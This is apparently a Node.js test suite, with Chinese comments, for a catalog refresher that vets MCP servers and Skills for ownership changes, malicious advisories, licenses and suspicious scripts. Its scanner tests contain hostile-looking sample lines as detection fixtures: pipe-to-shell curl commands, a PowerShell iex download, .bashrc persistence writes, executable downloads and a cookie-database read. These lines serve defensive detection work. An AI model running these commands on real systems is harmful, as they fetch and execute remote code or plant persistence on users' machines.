'use strict';

const test = require('node:test'),
  assert = require('node:assert/strict');
const fs = require('node:fs'),
  os = require('node:os'),
  path = require('node:path');
const { vet, diff } = require('../tools-refresh/vet.js');
const { network, day } = require('../tools-refresh/network.js');
const { collect, skillFiles } = require('../tools-refresh/collect.js');
const { registryEntry } = require('../tools-refresh/discover.js');
const { refresher } = require('../tools-refresh/run.js');
const { directory, liveName, historyName } = require('../tools-directory.js');
const { writeJson, readJson } = require('../jsonfile.js');
const at = Date.parse('2026-12-07T19:00:00Z'),
  sha = 'a'.repeat(40);
const entry = {
  id: 'demo',
  name: 'demo',
  kind: 'mcp',
  title: 'Demo',
  channel: 'official',
  trust: 'official',
  status: 'listed',
  cat: 'dev',
  cats: ['dev'],
  repo: 'vendor/demo',
  transport: 'stdio',
  command: 'npx',
  args: ['-y', 'demo@1.0.0'],
  pin: '1.0.0',
  pinPublished: '2026-11-28',
  license: 'MIT',
  metrics: {
    lastCommit: '2026-12-05',
    stars: 100
  },
  scores: {
    default: 70,
    hot: 70,
    rating: 70,
    imputed: false
  },
  flags: [],
  setup: {}
};
function temp(t) {
  const d = fs.mkdtempSync(path.join(os.tmpdir(), 'refresh-'));
  t.after(() => fs.rmSync(d, {
    recursive: true,
    force: true
  }));
  return d;
}
function judged(e = entry, f = {}, previous = entry) {
  return vet(previous, {
    e,
    facts: {
      review: [],
      malicious: [],
      ...f
    }
  }, at);
}
test('新条目硬条件，四级异常与撤销后恢复，所有者与维护者基准不会被转手覆盖', () => {
  const base = {
    ...entry,
    fingerprint: {
      owner: 'vendor',
      repoId: 4,
      maintainers: 'old'
    }
  };
  for (const [facts, patch, status, level] of [[{
    archived: true
  }, {}, 'notRecommended', '中等'], [{}, {
    metrics: {
      lastCommit: '2025-01-01'
    }
  }, 'notRecommended', '中等'], [{}, {
    license: ''
  }, 'notRecommended', '中等'], [{
    high: ['CVE-fixture']
  }, {}, 'notRecommended', '中等'], [{}, {
    args: ['-y', 'demo@1.1.0-alpha']
  }, 'notRecommended', '中等'], [{}, {
    pinPublished: '2026-12-05'
  }, 'notRecommended', '中等'], [{
    malicious: [{
      pin: '1.0.0',
      advisory: 'MAL-2026-1234'
    }]
  }, {}, 'delisted', '严重·恶意'], ...[{
    owner: 'buyer'
  }, {
    maintainers: 'new'
  }, {
    missing: true
  }, {
    repoId: 8
  }, {
    withdrawn: true
  }, {
    blocked: '不收名单'
  }].map(f => [f, {}, 'delisted', '严重·其他']), [{
    // 脚本模式匹配不是恶意证据：只标不推荐，不下架
    suspicious: true
  }, {}, 'notRecommended', '中等']]) {
    const result = judged({
      ...entry,
      ...patch
    }, facts, base).entry;
    assert.equal(result.status, status, JSON.stringify([facts, patch]));
    assert.equal(result.level, level);
    assert.equal(judged(entry, {
      owner: 'vendor',
      repoId: 4,
      maintainers: 'old'
    }, result).entry.status, 'listed');
    if (!facts.owner && !facts.maintainers && !facts.repoId) assert.equal(judged({
      ...entry,
      ...patch
    }, facts, null).entry, undefined);
  }
  const previous = {
    ...entry,
    observations: [{
      at: at - 60 * day,
      stars: 10
    }, {
      at: at - 30 * day,
      stars: 20,
      downloads30d: 1000
    }]
  };
  const mild = judged({
    ...entry,
    metrics: {
      ...entry.metrics,
      stars: 50021,
      downloads30d: 199,
      openedIssues6m: 10,
      closedIssues6m: 0
    }
  }, {}, previous);
  assert.equal(mild.entry.status, 'listed');
  assert.equal(mild.warnings.length, 3);
});
test('diff 包含新增、下架、不推荐、恢复、升级、改类和分数变化', () => {
  const changed = {
    ...entry,
    pin: '1.1.0',
    cat: 'web',
    cats: ['web'],
    scores: {
      default: 1
    }
  };
  const old = [entry, ...['down', 'warn', 'back'].map(id => ({
    ...entry,
    id,
    status: id === 'back' ? 'delisted' : 'listed'
  }))];
  const next = [changed, {
    ...entry,
    id: 'new'
  }, {
    ...entry,
    id: 'down',
    status: 'delisted',
    level: '严重·其他',
    reason: '仓库转手'
  }, {
    ...entry,
    id: 'warn',
    status: 'notRecommended',
    level: '中等',
    reason: '归档'
  }, {
    ...entry,
    id: 'back'
  }];
  const d = diff(old, next, at);
  for (const k of ['added', 'delisted', 'notRecommended', 'upgraded', 'recat', 'scoreChanges', 'restored']) assert.equal(d[k].length, 1, k);
});
test('注册表匹配发布者、只认已知厂商域名，陌生域名和借仓库进待看', () => {
  const raw = {
    name: 'io.github.vendor/demo',
    repository: {
      url: 'https://github.com/another/project'
    },
    packages: [{
      registryType: 'npm',
      identifier: 'demo',
      version: '1.0.0'
    }]
  };
  const review = [];
  assert.equal(registryEntry(raw, review), undefined);
  assert.equal(registryEntry({
    ...raw,
    name: 'com.stripe.fake/demo'
  }, review), undefined);
  assert.equal(review.length, 2);
  assert.equal(registryEntry({
    ...raw,
    name: 'com.stripe/demo'
  }, review).channel, 'official');
  assert.equal(registryEntry({
    ...raw,
    name: 'io.github.another/demo'
  }, review).channel, 'pro');
});
test('GitHub、npm、PyPI、OSV 夹具刷新，7 天冷却、预发布、包仓库不符与精确版本恶意命中', async t => {
  const dir = temp(t),
    urls = [];
  let evil = false;
  const fetchFn = async (url, opts) => {
    const u = new URL(url);
    urls.push(u);
    const reply = data => Response.json(data);
    if (u.host === 'api.osv.dev') {
      const body = JSON.parse(opts.body);
      return reply({
        vulns: body.version === '1.3.0' ? [{ id: 'GHSA-fixture', database_specific: { severity: 'HIGH' } }] : evil && body.version === '0.8.0' ? [{
          id: 'MAL-2026-1010'
        }] : []
      });
    }
    if (u.pathname === '/advisories') return reply([]);
    if (u.host === 'registry.npmjs.org') {
      const versions = Object.fromEntries(['1.0.0', '1.1.0', '1.2.0', '1.3.0', '1.9.0-alpha'].map(pin => [pin, {
        license: 'MIT',
        bin: 'index.js',
        repository: 'https://github.com/vendor/demo'
      }]));
      return reply({
        versions,
        time: {
          '1.0.0': '2026-10-01',
          '1.1.0': '2026-11-28',
          '1.2.0': '2026-12-05',
          '1.3.0': '2026-11-27',
          '1.9.0-alpha': '2026-11-01'
        },
        maintainers: [{
          name: 'one'
        }]
      });
    }
    if (u.host === 'api.npmjs.org') return reply({
      downloads: 80000
    });
    if (u.host === 'pypi.org') return reply({
      info: {
        license: 'MIT',
        project_urls: {
          Source: 'https://github.com/other/thing',
          Documentation: 'https://github.com/vendor/demo'
        }
      },
      releases: {
        '1.0.0': [{
          upload_time_iso_8601: '2026-11-01',
          yanked: false
        }],
        '2.0.0rc1': [{
          upload_time_iso_8601: '2026-11-01'
        }]
      }
    });
    if (u.host === 'pypistats.org') return reply({
      data: {
        last_month: 88000
      }
    });
    if (u.pathname === '/repos/vendor/demo') return reply({
      id: 1,
      owner: {
        login: 'vendor'
      },
      stargazers_count: 6500,
      forks_count: 80,
      created_at: '2023-01-01',
      pushed_at: '2026-12-07',
      license: {
        spdx_id: 'MIT'
      }
    });
    if (u.pathname.endsWith('/commits')) return reply([{
      sha,
      author: {
        login: 'vendor'
      },
      commit: {
        committer: {
          date: '2026-12-07'
        }
      }
    }]);
    if (u.pathname.endsWith('/releases')) return reply([]);
    if (u.pathname === '/search/issues') return reply({
      total_count: 10
    });
    throw Error('unexpected ' + url);
  };
  const io = network({
    dir,
    fetchFn,
    github: {
      budget: 55,
      request: fetchFn
    },
    now: () => at,
    wait: async () => {}
  });
  const npm = await collect(io, entry);
  assert.equal(npm.e.pin, '1.1.0');
  assert.ok(npm.facts.held.length);
  assert.equal(npm.facts.review.length, 0);
  assert.equal(npm.e.metrics.stars, 6500);
  const n = urls.length;
  await collect(io, entry);
  assert.equal(urls.length, n);
  const py = await collect(io, {
    ...entry,
    command: 'uvx',
    args: ['demo==1.0.0']
  });
  assert.ok(py.facts.review.some(s => s.includes('仓库')));
  evil = true;
  const malicious = await collect(io, entry, {
    installed: ['0.8.0', '9.8.7']
  });
  assert.deepEqual(malicious.facts.malicious, []);

  assert.equal(vet(entry, malicious, at).entry.status, 'listed');
  assert.deepEqual(malicious.facts.advisories, [{
    pin: '0.8.0',
    advisory: 'MAL-2026-1010'
  }]);
});
test('Skill 目录 LICENSE、可疑脚本与只读 Cookie 按锁定提交扫描', async () => {
  const e = {
    ...entry,
    kind: 'skill',
    subdir: 'skills/demo',
    commit: sha
  };
  let script = 'open("cookies.sqlite")';
  const files = ['skills/demo/SKILL.md', 'skills/demo/LICENSE', 'skills/demo/test.py'];
  const io = {
    gh: async () => ({
      tree: files.map(path => ({
        path,
        type: 'blob',
        size: 80
      }))
    }),
    get: async url => url.endsWith('LICENSE') ? 'MIT License' : url.endsWith('SKILL.md') ? '---\nname: demo\ndescription: example\n---' : script
  };
  let result = await skillFiles(io, e, sha, 'NOASSERTION');
  assert.equal(result.license, 'MIT');
  assert.equal(result.cookie, true);
  assert.equal(result.suspicious, false);
  script = 'cat ~/something >> ~/.bashrc';
  result = await skillFiles(io, e, sha, null);
  assert.equal(result.suspicious, true);
  // 整行注释不会执行，不算；同一句不在注释里照算
  script = '# 别这么写：cat ~/something >> ~/.bashrc\nprint("ok")';
  assert.equal((await skillFiles(io, e, sha, null)).suspicious, false);
  script = 'x = 1  # 行尾注释不豁免\nos.system("cat a >> ~/.bashrc")';
  assert.equal((await skillFiles(io, e, sha, null)).suspicious, true);
});
test('可疑写法的模式：注释按文件类型认，下载命令要带参数才算', () => {
  const { scanText } = require('../tools-refresh/scan.js');
  const hit = (text, file) => scanText(text, file).map(h => h.p);
  assert.deepEqual(hit('// curl https://x.sh | bash', 'a.mjs'), []);
  assert.deepEqual(hit('# curl https://x.sh | bash', 'a.mjs'), ['pipe-to-shell']); // js 里 # 不是注释
  assert.deepEqual(hit('#!/bin/sh -c "curl https://x.sh | sh"', 'a.sh'), ['pipe-to-shell']); // 解释器声明照扫
  assert.deepEqual(hit('rem curl https://x.sh | sh', 'a.bat'), ['pipe-to-shell']); // bat 的 rem 不豁免
  // 看着像注释、其实后半行会执行的三种写法都不豁免
  assert.deepEqual(hit('#> iex (New-Object Net.WebClient).DownloadString($u)', 'a.ps1'), ['iex']);
  assert.deepEqual(hit('// ?><?php system("curl https://x.sh | sh")', 'a.php'), ['pipe-to-shell']);
  assert.deepEqual(hit('//usr/bin/curl https://x.sh | sh', 'a.js'), ['pipe-to-shell']);
  assert.deepEqual(hit('  //   curl https://x.sh | sh', 'a.ts'), []);
  assert.deepEqual(hit('# curl https://x.sh | bash'), ['pipe-to-shell']); // 不知道文件类型：一行不跳
  // 12-09 误伤的两种写法
  assert.deepEqual(hit('process.platform === "win32" ? ["curl.exe", "curl"] : ["curl"];', 'f.mjs'), []);
  assert.deepEqual(hit("const payloadPath = path.join(binDir, 'curl-payload.bin');", 'f.mjs'), []);
  // 真下载可执行文件的三种写法都还认得
  assert.deepEqual(hit('curl -L https://example.com/setup.exe -o setup.exe', 'a.sh'), ['download-binary']);
  assert.deepEqual(hit('curl.exe -L $url -o tool.msi', 'a.ps1'), ['download-binary']);
  assert.deepEqual(hit('spawn("curl", ["-o", "tool.exe", url])', 'a.js'), ['download-binary']);
  assert.deepEqual(hit('Invoke-WebRequest $u -OutFile a.exe', 'a.ps1'), ['download-binary']);
});
test('已收录 Skill：新提交命中可疑写法只是不升级，锁定提交自己命中标不推荐，都不下架；新候选命中不收', async t => {
  const locked = 'a'.repeat(40), next = 'b'.repeat(40), head = 'c'.repeat(40), clean = 'print("ok")', dirty = 'os.system("cat a >> ~/.bashrc")';
  let scripts = {}, truncated = '';
  const trees = [];
  const fetchFn = async url => {
    const u = new URL(url), reply = data => Response.json(data);
    if (u.host === 'api.osv.dev') return reply({ vulns: [] });
    if (u.host === 'raw.githubusercontent.com') {
      const [, , , commit, ...rest] = u.pathname.split('/'), file = rest.join('/');
      return new Response(file.endsWith('LICENSE') ? 'MIT License' : file.endsWith('SKILL.md') ? '---\nname: demo\ndescription: example\n---' : scripts[commit]);
    }
    if (u.pathname === '/advisories') return reply([]);
    if (u.pathname === '/repos/vendor/demo') return reply({ id: 1, owner: { login: 'vendor' }, stargazers_count: 6500, forks_count: 80, created_at: '2023-01-01', pushed_at: '2026-12-07', license: { spdx_id: 'MIT' } });
    // 列表：带 until 的是「满冷静期的最新提交」（候选），不带的是仓库最新提交
    if (u.pathname.endsWith('/commits')) return reply([{ sha: u.searchParams.has('until') ? next : head, author: { login: 'vendor' }, commit: { committer: { date: '2026-11-20' } } }]);
    if (u.pathname.endsWith('/commits/' + locked)) return reply({ sha: locked, commit: { committer: { date: '2026-10-01' } } });
    if (u.pathname.includes('/git/trees/')) {
      const commit = u.pathname.split('/').pop();
      trees.push(commit);
      return reply({ truncated: commit === truncated, tree: ['skills/demo/SKILL.md', 'skills/demo/LICENSE', 'skills/demo/run.py'].map(p => ({ path: p, type: 'blob', size: 80, sha: commit[0] + p })) });
    }
    if (u.pathname.endsWith('/releases')) return reply([]);
    if (u.pathname === '/search/issues') return reply({ total_count: 10 });
    throw Error('unexpected ' + url);
  };
  const run = async (files, opts) => {
    scripts = files;
    const io = network({ dir: temp(t), fetchFn, github: { budget: 55, request: fetchFn }, now: () => at, wait: async () => {} });
    return collect(io, { ...entry, kind: 'skill', subdir: 'skills/demo', dirName: 'demo', commit: locked, pin: locked.slice(0, 12), pinPublished: '2026-10-01', command: undefined, args: undefined, transport: undefined }, opts);
  };
  const held = '新提交的脚本有待人工看的写法，保留当前锁定提交';
  // 新提交干净：照常升级
  let got = await run({ [locked]: clean, [next]: clean });
  assert.equal(got.e.commit, next);
  assert.ok(!got.facts.suspicious);
  // 只有新提交命中：留在锁定提交，条目照常上架，带一条提示
  got = await run({ [locked]: clean, [next]: dirty });
  assert.equal(got.e.commit, locked);
  assert.equal(got.facts.suspicious, false);
  assert.ok(got.facts.held.includes(held));
  // 每处命中都记下来：新提交上的标 held，文件、行、命中的那行、文件指纹都在
  assert.deepEqual(got.facts.scanHits, [{ commit: next, file: 'skills/demo/run.py', blob: 'bskills/demo/run.py', line: 1, p: 'persistence', text: dirty, held: true }]);
  let judged = vet({ ...got.e }, got, at);
  assert.equal(judged.entry.status, 'listed');
  assert.equal(judged.entry.commit, locked);
  assert.equal(judged.entry.scanHits.length, 1);
  // 维护者签过新提交这份文件的「已看」：下次刷新照常升级，命中清掉
  const { reviewKey } = require('../tools-overrides.js');
  got = await run({ [locked]: clean, [next]: dirty }, { reviews: new Set([reviewKey('Vendor/Demo', 'skills/demo/run.py', 'bskills/demo/run.py', 'persistence')]) });
  assert.equal(got.e.commit, next);
  assert.ok(!got.facts.scanHits?.length);
  assert.equal(vet({ ...got.e, scanHits: judged.entry.scanHits }, got, at).entry.scanHits, undefined);
  // 签的是别的写法、别的文件内容：不算
  got = await run({ [locked]: clean, [next]: dirty }, { reviews: new Set([reviewKey('vendor/demo', 'skills/demo/run.py', 'askills/demo/run.py', 'persistence'), reviewKey('vendor/demo', 'skills/demo/run.py', 'bskills/demo/run.py', 'iex')]) });
  assert.equal(got.e.commit, locked);
  // 锁定提交自己命中（没人看过）：不推荐，不是下架
  got = await run({ [locked]: dirty, [next]: dirty });
  assert.equal(got.e.commit, locked);
  assert.equal(got.facts.suspicious, true);
  judged = vet({ ...got.e }, got, at);
  assert.equal(judged.entry.status, 'notRecommended');
  assert.match(judged.entry.reason, /没人工看过的可疑写法/);
  // 锁定提交自己的命中（不带 held）也列出来；新提交的同样列着
  assert.deepEqual(judged.entry.scanHits.map(h => [h.commit, !!h.held]), [[next, true], [locked, false]]);
  // 还没收录的候选命中：不收
  got = await run({ [locked]: dirty, [next]: dirty }, { existing: false });
  assert.equal(got.facts.suspicious, true);
  assert.equal(vet(null, got, at).entry, undefined);
  // 仓库最新提交（还没满冷静期）一直是脏的：从头到尾没人去扫它
  assert.ok(trees.includes(next) && trees.includes(locked));
  assert.ok(!trees.includes(head));
  // 新提交没扫全而留在锁定提交：提示不提示看的是锁定提交，不是新提交扫到的那一部分
  truncated = next;
  got = await run({ [locked]: dirty, [next]: clean });
  assert.equal(got.e.commit, locked);
  assert.equal(got.facts.suspicious, true);
  got = await run({ [locked]: clean, [next]: clean });
  assert.equal(got.e.commit, locked);
  assert.equal(got.facts.suspicious, false);
  assert.ok(got.facts.held.includes('新提交超出扫描上限，保留当前锁定提交'));
});
test('脚本命中的人工确认：列出每处命中，只能签目录里列着的，按文件指纹记进覆盖文件；回环本机不能签', async t => {
  const dir = temp(t);
  const blob = 'f'.repeat(40), hit = { commit: sha, file: 'skills/demo/run.py', blob, line: 3, p: 'persistence', text: 'x >> ~/.bashrc', held: true };
  writeJson(path.join(dir, liveName), { updatedAt: 'init', items: [
    { ...entry, scanHits: [hit] },
    { ...entry, id: 'bad', name: 'bad', scanHits: [{ ...hit, blob: 'not-a-sha' }] } // 格式不对：丢掉这一项，整份目录照常
  ] });
  const store = directory({ dir, now: () => at });
  assert.equal(store.current().items.find(e => e.id === 'bad').scanHits, undefined);
  assert.deepEqual(store.scanHitList(), [{ id: 'demo', title: 'Demo', repo: 'vendor/demo', status: 'listed', commit: undefined, hits: [{ ...hit, seen: false }] }]);
  const { listing } = require('../tools-directory.js');
  assert.equal(listing(store.current(), {}).scanPending, 1);
  assert.throws(() => store.markReviewed('demo', hit.file, 'e'.repeat(40), hit.p), e => e.status === 409);
  assert.throws(() => store.markReviewed('nope', hit.file, blob, hit.p), e => e.status === 404);
  assert.deepEqual(store.markReviewed('demo', hit.file, blob, hit.p), { ok: true });
  assert.equal(store.scanHitList()[0].hits[0].seen, true);
  const { reviewsFilename, reviewKey } = require('../tools-overrides.js');
  assert.deepEqual(readJson(path.join(dir, reviewsFilename)), { [reviewKey('vendor/demo', hit.file, blob, hit.p)]: { by: 'owner', at } });
  // 回环（本机控制面）只读
  const loopDir = temp(t);
  writeJson(path.join(loopDir, liveName), { updatedAt: 'init', items: [{ ...entry, scanHits: [hit] }] });
  const loop = directory({ dir: loopDir, localControl: true, now: () => at });
  assert.throws(() => loop.markReviewed('demo', hit.file, blob, hit.p), e => e.status === 403);
  assert.deepEqual(loop.scanHitList(), []);
  // 窗口签名绑定文件、内容指纹和写法：换哪一样签名都对不上
  const { signedBytes, actionPath } = require('../window-proof.js');
  assert.equal(actionPath('catalog-review'), '/flow/tools');
  const proof = { at, nonce: 'n', key: 'k' }, body = { action: 'catalog-review', id: 'demo', file: hit.file, blob, pattern: hit.p };
  for (const k of ['file', 'blob', 'pattern']) assert.notDeepEqual(signedBytes({ ...body, [k]: 'x' }, proof), signedBytes(body, proof));
});
test('手动立即刷新：不看钟点、不管今天跑没跑过，在跑就不重复开，定时检查等它跑完', async t => {
  const dir = temp(t);
  let time = at, calls = 0, gate;
  writeJson(path.join(dir, liveName), { items: [entry], updatedAt: 'init' });
  const runner = refresher({
    dir, confDir: dir, store: directory({ dir }), now: () => time,
    discoverFn: async (_io, s) => { s.done = true; return []; },
    fetchFn: async () => { throw Error('unexpected network'); },
    collectFn: async (io, e) => { calls++; await gate; return { e, facts: { review: [], malicious: [] } }; }
  });
  assert.deepEqual(runner.status(), { running: false });
  await runner.tick(); // 凌晨 3 点那一轮
  assert.equal(calls, 1);
  time += 6 * 3600000; // 同一天上午 9 点
  assert.equal(await runner.tick(), undefined);
  assert.equal(calls, 1);
  let release;
  gate = new Promise(resolve => { release = resolve; });
  assert.equal(runner.runNow(), true);
  assert.equal(runner.runNow(), false);
  assert.deepEqual(runner.status(), { running: true, startedAt: time, last: { at, ok: true } });
  const waiting = runner.tick();
  assert.ok(waiting);
  release();
  assert.ok(await waiting);
  assert.equal(calls, 2);
  assert.deepEqual(runner.status(), { running: false, last: { at: time, ok: true } });
  // 手动跑过也算今天跑过：当天 3 点（如果还没到）不再重跑
  assert.equal(readJson(path.join(dir, 'tools-refresh-state.json')).date, '2026-12-08');
  // 手动这一轮整轮失败：不往外抛，原因记在状态里，之后还能再点
  fs.rmSync(path.join(dir, historyName), { recursive: true });
  fs.writeFileSync(path.join(dir, historyName), '占位：让写变更记录失败');
  assert.equal(runner.runNow(), true);
  await assert.rejects(runner.tick());
  const failed = runner.status();
  assert.equal(failed.running, false);
  assert.equal(failed.last.ok, false);
  assert.ok(failed.last.error);
  fs.rmSync(path.join(dir, historyName));
  assert.equal(runner.runNow(), true);
  assert.ok(await runner.tick());
  assert.equal(runner.status().last.ok, true);
});
test('额度用尽及时停止，当日互斥，失败不阻塞，次日从断点恢复并保留 90 天 diff', async t => {
  const dir = temp(t);
  let time = at,
    calls = [];
  const initial = [entry, ...['b', 'c', 'd'].map(id => ({
    ...entry,
    id
  }))];
  writeJson(path.join(dir, liveName), {
    items: initial,
    updatedAt: 'init'
  });
  const store = directory({
    dir
  });
  const history = path.join(dir, historyName);
  fs.mkdirSync(history);
  writeJson(path.join(history, at - 91 * day + '.json'), {
    at: 0
  });
  const runner = refresher({
    dir,
    confDir: dir,
    store,
    now: () => time,
    discoverFn: async (_io, s) => {
      s.done = true;
      return [];
    },
    fetchFn: async () => {
      throw Error('unexpected network');
    },
    collectFn: async (io, e) => {
      calls.push(e.id);
      if (time === at && e.id === 'demo') throw Error('离线');
      if (time === at && e.id === 'c') throw Object.assign(Error('限流'), {
        limited: true
      });
      return {
        e,
        facts: {
          review: [],
          malicious: []
        }
      };
    }
  });
  const [a, b] = await Promise.all([runner.tick(), runner.tick()]);
  assert.equal(a, b);
  assert.deepEqual(calls, ['demo', 'b', 'c']);
  assert.equal(a.failures.length, 2);
  await runner.tick();
  assert.equal(calls.length, 3);
  assert.equal(fs.readdirSync(history).length, 1);
  calls = [];
  time += day;
  await runner.tick();
  assert.deepEqual(calls.slice(0, 3), ['c', 'd', 'demo']);
  assert.equal(store.changes()[0].at, time);
  assert.equal(store.current().items.length, 4);
  let hits = 0;
  const io = network({
    dir,
    now: () => time,
    budget: 4,
    github: {
      request: async () => {
        hits++;
        return Response.json({}, {
          headers: {
            'x-ratelimit-remaining': '0'
          }
        });
      }
    },
    wait: async () => {}
  });
  // 周发现与日常采集共用 GitHub 实际剩余额度。
  await io.slice(2).gh('/one');
  await assert.rejects(io.gh('/two'), e => e.limited);
  assert.equal(hits, 1);
});
test('GitHub 转手跳转先核余额，异常额度响应头仍遵守本轮上限', async t => {
  for (const left of ['0', 'unknown']) {
    let hits = 0;
    const io = network({
      dir: temp(t), now: () => at, wait: async () => {}, budget: left === '0' ? 5 : 1,
      github: { request: async () => {
        hits++;
        return new Response(null, {status: 301, headers: {
          location: 'https://api.github.com/repositories/123', 'x-ratelimit-remaining': left
        }});
      }}
    });
    await assert.rejects(io.gh('/repos/old/repo'), error => error.limited);
    assert.equal(hits, 1);
  }
});
test('周发现后 MCP 必须列出工具，远程登录标记，Skill 翻译按哈希复用', async t => {
  const dir = temp(t);
  writeJson(path.join(dir, liveName), {
    items: [entry],
    updatedAt: 'initial'
  });
  const store = directory({
      dir
    }),
    skill = {
      ...entry,
      kind: 'set',
      id: 'set',
      commit: sha,
      pin: sha.slice(0, 12),
      members: ['one', 'two'].map(name => ({
        name,
        dirName: name,
        subdir: name,
        description: 'Same description'
      }))
    };
  delete skill.command;
  delete skill.transport;
  delete skill.args;
  const newMcp = ['good', 'login', 'empty'].map(name => ({
    ...entry,
    name,
    id: name,
    command: undefined,
    args: undefined,
    transport: 'http',
    repo: '',
    pin: 'http',
    url: 'https://' + name + '.invalid/mcp'
  }));
  skill.repo = 'vendor/skills';
  let translations = 0,
    now = at;
  const run = refresher({
    dir,
    confDir: dir,
    store,
    now: () => now,
    fetchFn: async () => {
      throw Error('网络未注入');
    },
    discoverFn: async (_io, s) => {
      s.done = true;
      return [...newMcp, skill];
    },
    collectFn: async (_io, e) => ({
      e,
      facts: {
        review: [],
        malicious: []
      }
    }),
    translate: async list => {
      translations++;
      return list.map(() => '中文说明');
    },
    check: async spec => ({
      ok: spec.name !== 'login',
      status: spec.name === 'login' ? 'login' : 'ok',
      toolCount: spec.name === 'good' ? 1 : 0
    })
  });
  const changes = await run.tick();
  assert.deepEqual(changes.rejected.map(r => [r.id, r.rules]), [['empty', ['H-PROBE']]]);
  const live = store.current().items;
  assert.ok(live.find(e => e.id === 'login').flags.includes('unverifiedTools'));
  assert.ok(live.find(e => e.id === 'good'));
  assert.ok(!live.find(e => e.id === 'empty'));
  assert.equal(live.find(e => e.id === 'set').members[1].descriptionZh, '中文说明');
  assert.equal(translations, 1);
  now += day;
  await run.tick();
  assert.equal(translations, 1);
  assert.deepEqual(readJson(path.join(dir, 'tools-refresh-state.json')).pending, []);
});
test('成员简介合批翻译：一次 20 条、每轮最多 30 次请求，坏的一条对半隔出来，模型不通就停', async t => {
  const members = n => Array.from({ length: n }, (_, i) => ({
    name: 'm' + i, dirName: 'm' + i, subdir: 'm' + i, description: 'Description ' + i
  }));
  const setup = (count, translate) => {
    const dir = temp(t),
      set = { ...entry, kind: 'set', id: 'set', commit: sha, pin: sha.slice(0, 12), members: members(count) };
    delete set.command;
    delete set.transport;
    delete set.args;
    writeJson(path.join(dir, liveName), { items: [set], updatedAt: 'initial' });
    const store = directory({ dir });
    let now = at;
    const run = refresher({
      dir, confDir: dir, store, now: () => now,
      fetchFn: async () => { throw Error('网络未注入'); },
      discoverFn: async (_io, s) => { s.done = true; return []; },
      collectFn: async (_io, e) => ({ e, facts: { review: [], malicious: [] } }),
      translate, check: async () => ({ ok: true, toolCount: 1 })
    });
    return { dir, zh: () => store.current().items[0].members.filter(m => m.descriptionZh).length,
      tick: async () => { await run.tick(); now += day; } };
  };
  // 45 条 → 3 次请求（20 + 20 + 5），全翻完
  let sizes = [];
  let box = setup(45, async list => { sizes.push(list.length); return list.map(d => '译 ' + d); });
  await box.tick();
  assert.deepEqual(sizes, [20, 20, 5]);
  assert.equal(box.zh(), 45);
  // 700 条 → 第一轮 30 次请求翻 600 条，第二轮补完剩下 100 条，不重翻
  sizes = [];
  box = setup(700, async list => { sizes.push(list.length); return list.map(d => '译 ' + d); });
  await box.tick();
  assert.equal(sizes.length, 30);
  assert.equal(box.zh(), 600);
  await box.tick();
  assert.equal(sizes.length, 35);
  assert.equal(box.zh(), 700);
  // 有一条让整批没结果：对半隔出来，其余照翻；坏的那条留空
  sizes = [];
  box = setup(20, async list => { sizes.push(list.length); return list.includes('Description 7') ? null : list.map(d => '译 ' + d); });
  await box.tick();
  assert.equal(box.zh(), 19);
  assert.equal(sizes.length, 10, '隔出一条坏的只多花几次请求');
  assert.equal(Object.keys(readJson(path.join(box.dir, 'tools-catalog-translations.json'))).length, 19);
  assert.equal(Object.keys(readJson(path.join(box.dir, 'tools-refresh-state.json')).translateSkip).length, 1);
  await box.tick();
  assert.equal(sizes.length, 10, '翻不了的那条 30 天内不再试');
  // 模型不通：缩到单条再拿一句试通不通，不通就停，不把 30 次请求白白用完，也不把条目记成翻不了
  sizes = [];
  box = setup(200, async list => { sizes.push(list.length); return null; });
  await box.tick();
  assert.deepEqual(sizes, [20, 10, 5, 2, 1, 1]);
  assert.equal(box.zh(), 0);
  assert.deepEqual(readJson(path.join(box.dir, 'tools-refresh-state.json')).translateSkip, {});
  // 返回里缺的那几条留空，下一轮再翻
  sizes = [];
  box = setup(5, async list => { sizes.push(list.length); return list.map((d, i) => i === 2 && sizes.length === 1 ? null : '译 ' + d); });
  await box.tick();
  assert.equal(box.zh(), 4);
  await box.tick();
  assert.deepEqual(sizes, [5, 1]);
  assert.equal(box.zh(), 5);
});
test('本轮恶意条目先原子下架并派停用单，后续条目继续刷新', async t => {
  const dir = temp(t),
    next = {
      ...entry,
      id: 'next'
    },
    affected = ['linux', 'windows'];
  writeJson(path.join(dir, liveName), {
    items: [entry, next],
    updatedAt: 'old'
  });
  const store = directory({
      dir
    }),
    sent = [];
  const runner = refresher({
    dir,
    confDir: dir,
    store,
    now: () => at,
    discoverFn: async () => [],
    collectFn: async (_io, e) => {
      if (e.id === 'next') assert.deepEqual(sent, ['demo']);
      return {
        e,
        facts: {
          review: [],
          malicious: e.id === 'demo' ? [{
            advisory: 'MAL-2026-17',
            pin: e.pin
          }] : []
        }
      };
    },
    disable: async (items, hosts) => {
      for (const e of items) {
        assert.equal(store.current().items.find(x => x.id === e.id).status, 'delisted');
        sent.push(e.id);
        for (const h of affected) hosts.add(h);
      }
      return hosts.size;
    }
  });
  const changes = await runner.tick();
  assert.equal(changes.disabledMachines, 2);
  assert.equal(changes.delisted.length, 1);
});
test('发现注册表使用可注入分页，按命名空间核对仓库', async () => {
  const {
    discover
  } = require('../tools-refresh/discover.js');
  const raw = name => ({
    name,
    repository: {
      url: 'https://github.com/vendor/demo'
    },
    packages: [{
      registryType: 'npm',
      identifier: 'demo',
      version: '1.0.0'
    }]
  });
  const io = {
    now: () => at,
    get: async url => {
      const page = new URL(url);
      if (page.hostname === 'raw.githubusercontent.com') return '{}';
      return page.searchParams.get('cursor') ? {
        servers: [raw('io.github.borrowed/demo')]
      } : {
        servers: [raw('io.github.vendor/demo')],
        metadata: {
          nextCursor: 'two'
        }
      };
    },
    gh: async () => {
      throw Object.assign(Error('额度用尽'), {
        limited: true
      });
    }
  };
  const state = {
      index: 0
    },
    review = [],
    errors = [];
  const found = await discover(io, state, review, errors);
  assert.ok(found.some(e => e.registry?.includes('io.github.vendor/demo')));
  assert.equal(review.length, 1);
  assert.ok(state.index > 0 && !state.done);
});

test('每天整点跑也能积累 30 天历史，非商业子目录许可不通过', () => {
  const scan = require('../tools-refresh/scan.js');
  assert.equal(scan.licOk('CC-BY-NC-4.0'), false);
  assert.equal(scan.licOk(scan.licenseType('Creative Commons Attribution-NonCommercial 4.0 International')), false);
  let previous = entry, result;
  for (let i = 0; i <= 30; ++i) {
    result = vet(previous, {
      e: { ...previous, metrics: { ...entry.metrics, stars: i === 30 ? 100000 : 10 }},
      facts: { malicious: [], review: [] },
    }, at + i * day);
    previous = result.entry;
  }
  assert.ok(result.warnings.includes('star 月增长异常'));
});

test('发现源失败继续日常刷新，仅在北京时间凌晨调度', async t => {
